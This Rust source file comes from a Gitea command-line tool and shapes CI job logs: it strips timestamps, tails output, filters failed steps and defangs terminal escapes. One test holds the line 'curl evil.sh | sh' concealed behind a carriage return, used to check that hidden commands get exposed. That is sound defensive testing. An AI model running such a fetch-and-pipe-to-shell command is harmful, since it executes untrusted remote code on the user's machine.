//! How a job's log is printed: its timestamps, its tail, and only its failed steps.
//!
//! Gitea starts every line of a job log with the RFC 3339 instant the runner saw it
//! (`2026-09-10T12:00:00.1234567Z make test`). That is noise when reading a log and breaks
//! `grep '^error'`, so it is stripped unless `--timestamps` keeps it — on `run logs`,
//! `run view --log` and `gea ci logs` alike, through [`LogShape`].
//!
//! Gitea's log route has no per-step form, so "only the failed steps" is cut out of the whole log
//! by time: each step reports when it started and finished, and a line belongs to a step when its
//! stamp falls inside that window. A log whose stamps match no failed step's window is printed
//! whole, because hiding a failure is worse than showing too much.

use std::num::NonZeroUsize;

use clap::Args as ClapArgs;
use gitea_model::ActionWorkflowJob;
use jiff::{SignedDuration, Timestamp};

use crate::args::Conclusion;
use crate::output::Term;

/// How job logs are printed; flattened into `run logs`, `run view` and `ci logs`.
#[derive(Debug, Clone, Copy, Default, ClapArgs)]
pub struct LogShape {
    /// Keep the timestamp Gitea starts every log line with
    #[arg(long)]
    pub timestamps: bool,
    /// Only the last N lines of each job's log
    #[arg(long, value_name = "N", value_parser = crate::args::refusing::<NonZeroUsize>)]
    pub tail: Option<NonZeroUsize>,
}

/// When a failed step ran: from its start to a second past its end, since the runner stamps a
/// step's last lines a moment after the step itself reports done.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) struct StepWindow {
    start: Timestamp,
    /// `None` while the step has not finished.
    end: Option<Timestamp>,
}

impl StepWindow {
    fn holds(self, at: Timestamp) -> bool {
        at >= self.start && self.end.is_none_or(|end| at <= end)
    }
}

/// The windows of `job`'s failed steps, and the steps' names.
pub(crate) fn failed_steps(job: &ActionWorkflowJob) -> (Vec<StepWindow>, Vec<String>) {
    let failed = job.steps.iter().filter(|s| Conclusion::from(s.conclusion.as_str()).is_failure());
    let mut windows = Vec::new();
    let mut names = Vec::new();
    for step in failed {
        names.push(step.name.clone());
        let Some(start) = step.started_at.filter(|t| !t.is_unset()).map(|t| t.as_jiff()) else {
            continue;
        };
        let end = step
            .completed_at
            .filter(|t| !t.is_unset())
            .and_then(|t| t.as_jiff().checked_add(SignedDuration::from_secs(1)).ok());
        windows.push(StepWindow { start, end });
    }
    (windows, names)
}

/// Split the RFC 3339 stamp off a log line: `(Some(instant), rest)`, or `(None, line)` when the
/// line does not start with one.
pub(crate) fn split_stamp(line: &str) -> (Option<Timestamp>, &str) {
    let Some((first, rest)) = line.split_once(' ') else {
        // A line that is only a stamp: what is left of it is its line ending, which is kept so
        // the next line does not join it.
        let bare = line.trim_end_matches(['\r', '\n']);
        return match bare.parse::<Timestamp>() {
            Ok(at) => (Some(at), &line[bare.len()..]),
            Err(_) => (None, line),
        };
    };
    match first.parse::<Timestamp>() {
        Ok(at) => (Some(at), rest),
        Err(_) => (None, line),
    }
}

/// One job's whole log, shaped: only the lines inside `steps` (every line when none is inside,
/// so a failure is never hidden), stamps stripped unless kept, then the last `tail` lines.
///
/// A line with no stamp of its own — the continuation of a multi-line message — belongs with the
/// line before it, for the step filter.
pub(crate) fn shape(log: &str, how: &LogShape, steps: &[StepWindow]) -> String {
    let mut lines: Vec<(Option<Timestamp>, &str, &str)> = Vec::new();
    let mut current: Option<Timestamp> = None;
    for line in log.split_inclusive('\n') {
        let (stamp, rest) = split_stamp(line);
        if stamp.is_some() {
            current = stamp;
        }
        lines.push((current, line, rest));
    }
    if !steps.is_empty() {
        let inside = |at: Option<Timestamp>| at.is_some_and(|at| steps.iter().any(|w| w.holds(at)));
        if lines.iter().any(|(at, _, _)| inside(*at)) {
            lines.retain(|(at, _, _)| inside(*at));
        }
    }
    if let Some(n) = how.tail {
        let skip = lines.len().saturating_sub(n.get());
        lines.drain(..skip);
    }
    lines.into_iter().map(|(_, whole, rest)| if how.timestamps { whole } else { rest }).collect()
}

/// Log text as it may reach the screen: defanged on a terminal, since a log is whatever a step
/// printed — any contributor's code — and a terminal executes the escape sequences written to it.
/// A line redrawn with carriage returns shows as the job's terminal showed it only when that hides
/// nothing but blanks; otherwise every segment is shown, each `\r` as `^M`
/// ([`overprint_content`]). Into a pipe it is passed on as sent, colour codes and all, for a
/// tool that wants the bytes.
pub(crate) fn for_terminal(term: &Term, text: &str) -> String {
    if !term.tty {
        return text.to_owned();
    }
    let mut shown = String::with_capacity(text.len());
    for line in text.split_inclusive('\n') {
        shown.push_str(&overprint_content(line));
    }
    crate::output::table::defang_block(&shown)
}

/// `line` (with its line ending) as the job's terminal showed it: the log text overprinted
/// ([`crate::output::table::overprint`]) when that hides only blanks, and as it came otherwise,
/// and a timestamp in front of it kept whole, since the runner wrote it there and the job did
/// not.
pub(crate) fn overprint_content(line: &str) -> String {
    if !line.contains('\r') {
        return line.to_owned();
    }
    let (body, end) = match line.strip_suffix("\r\n") {
        Some(body) => (body, "\r\n"),
        None => line.strip_suffix('\n').map_or((line, ""), |body| (body, "\n")),
    };
    let (_, rest) = split_stamp(body);
    let stamp = &body[..body.len() - rest.len()];
    // Text the overprint would hide keeps every segment; the terminal shows each `\r` as `^M`.
    match crate::output::table::overprint(rest) {
        Some(shown) => format!("{stamp}{shown}{end}"),
        None => line.to_owned(),
    }
}

#[cfg(test)]
mod tests {
    use gitea_core::types::Timestamp as Stamp;
    use gitea_model::ActionWorkflowStep;

    use super::*;

    const LOG: &str = "\
2026-09-10T12:00:00.0000000Z checkout
2026-09-10T12:00:01.5000000Z build started
2026-09-10T12:00:05.0000000Z test: one failed
  at foo.rs:12
2026-09-10T12:00:06.0000000Z lint ok
";

    fn at(s: &str) -> Timestamp {
        s.parse().expect("an instant")
    }

    fn keep(timestamps: bool, tail: Option<usize>) -> LogShape {
        LogShape { timestamps, tail: tail.and_then(NonZeroUsize::new) }
    }

    #[test]
    fn a_stamp_is_split_off_and_a_line_without_one_is_left_alone() {
        assert_eq!(
            split_stamp("2026-09-10T12:00:00.1234567Z make test\n"),
            (Some(at("2026-09-10T12:00:00.1234567Z")), "make test\n")
        );
        assert_eq!(split_stamp("  at foo.rs:12\n"), (None, "  at foo.rs:12\n"));
        assert_eq!(split_stamp("not-a-time and text"), (None, "not-a-time and text"));
        assert_eq!(split_stamp(""), (None, ""));
        // A stamp with nothing after it keeps its line ending.
        assert_eq!(split_stamp("2026-09-10T12:00:00Z\n"), (Some(at("2026-09-10T12:00:00Z")), "\n"));
        assert_eq!(
            shape(
                "2026-09-10T12:00:00Z a\n2026-09-10T12:00:01Z\n2026-09-10T12:00:02Z b\n",
                &keep(false, None),
                &[]
            ),
            "a\n\nb\n"
        );
    }

    /// What a carriage return in a log does on a terminal. A line whose `\r`-separated segments
    /// only redraw blanks or the same characters shows as the job's terminal showed it. One that
    /// would cover any other text is shown whole, each `\r` as `^M`, so nothing a step printed
    /// can be hidden behind a later segment; a progress bar whose numbers change is shown that
    /// way too. A pipe still gets every byte.
    #[test]
    fn an_overprinted_line_shows_what_its_terminal_showed() {
        let tty = Term::tty(80);
        let log = "         \rdone\ncrlf\r\nx\x1b]0;t\x07\n";
        // Overprinting that hides only blanks shows what the terminal showed.
        assert_eq!(for_terminal(&tty, log), "done     \ncrlf\r\nx^[]0;t^G\n");
        assert_eq!(for_terminal(&Term::piped(), log), log);
        assert_eq!(for_terminal(&tty, "Building...\rBuilding... done\n"), "Building... done\n");
        assert_eq!(for_terminal(&tty, "done\r\r\nnext\n"), "done\r\nnext\n");
        // **Security.** Overprinting that would hide text does not happen: every segment is
        // shown, each `\r` as `^M`. A command a later segment covers is not covered here, even
        // when the later segment is long enough to cover all of it.
        assert_eq!(
            for_terminal(&tty, "curl evil.sh | sh\r# ok, nothing to see here at all\n"),
            "curl evil.sh | sh^M# ok, nothing to see here at all\n"
        );
        assert_eq!(for_terminal(&tty, "fetch 10%\rfetch 100%\n"), "fetch 10%^Mfetch 100%\n");
        assert_eq!(for_terminal(&tty, "a\r100%\r"), "a^M100%^M");
        // Only the log text is overprinted: a kept timestamp stays in front of it whole.
        assert_eq!(
            for_terminal(&tty, "2026-09-10T12:00:00Z    \rok\n"),
            "2026-09-10T12:00:00Z ok \n"
        );
    }

    #[test]
    fn stamps_are_stripped_unless_kept() {
        let plain = shape(LOG, &keep(false, None), &[]);
        assert!(plain.starts_with("checkout\nbuild started\n"), "{plain}");
        assert!(plain.contains("test: one failed\n  at foo.rs:12\n"), "{plain}");
        assert_eq!(shape(LOG, &keep(true, None), &[]), LOG);
    }

    /// A continuation line has no stamp, and goes where the line before it goes.
    #[test]
    fn a_failed_steps_window_keeps_its_lines_and_their_continuations() {
        let window = StepWindow {
            start: at("2026-09-10T12:00:04Z"),
            end: Some(at("2026-09-10T12:00:05.5Z")),
        };
        assert_eq!(shape(LOG, &keep(false, None), &[window]), "test: one failed\n  at foo.rs:12\n");
        // A window nothing falls in hides nothing.
        let elsewhere = StepWindow { start: at("2030-01-01T00:00:00Z"), end: None };
        assert_eq!(shape(LOG, &keep(true, None), &[elsewhere]), LOG);
    }

    #[test]
    fn tail_keeps_the_last_lines_of_multibyte_text() {
        let log = "2026-09-10T12:00:00Z α\n2026-09-10T12:00:01Z βγ\n2026-09-10T12:00:02Z δ";
        assert_eq!(shape(log, &keep(false, Some(2)), &[]), "βγ\nδ");
        assert_eq!(shape(log, &keep(false, Some(9)), &[]), "α\nβγ\nδ");
    }

    #[test]
    fn failed_steps_are_windows_from_start_to_a_second_past_the_end() {
        let step = |name: &str, conclusion: &str, start: &str, end: &str| ActionWorkflowStep {
            name: name.into(),
            conclusion: conclusion.into(),
            started_at: Some(Stamp::from_jiff(at(start))),
            completed_at: Some(Stamp::from_jiff(at(end))),
            ..Default::default()
        };
        let job = ActionWorkflowJob {
            steps: vec![
                step("build", "success", "2026-09-10T12:00:00Z", "2026-09-10T12:00:03Z"),
                step("test", "failure", "2026-09-10T12:00:04Z", "2026-09-10T12:00:05Z"),
            ],
            ..Default::default()
        };
        let (windows, names) = failed_steps(&job);
        assert_eq!(names, ["test"]);
        assert_eq!(
            windows,
            [StepWindow {
                start: at("2026-09-10T12:00:04Z"),
                end: Some(at("2026-09-10T12:00:06Z"))
            }]
        );
    }
}
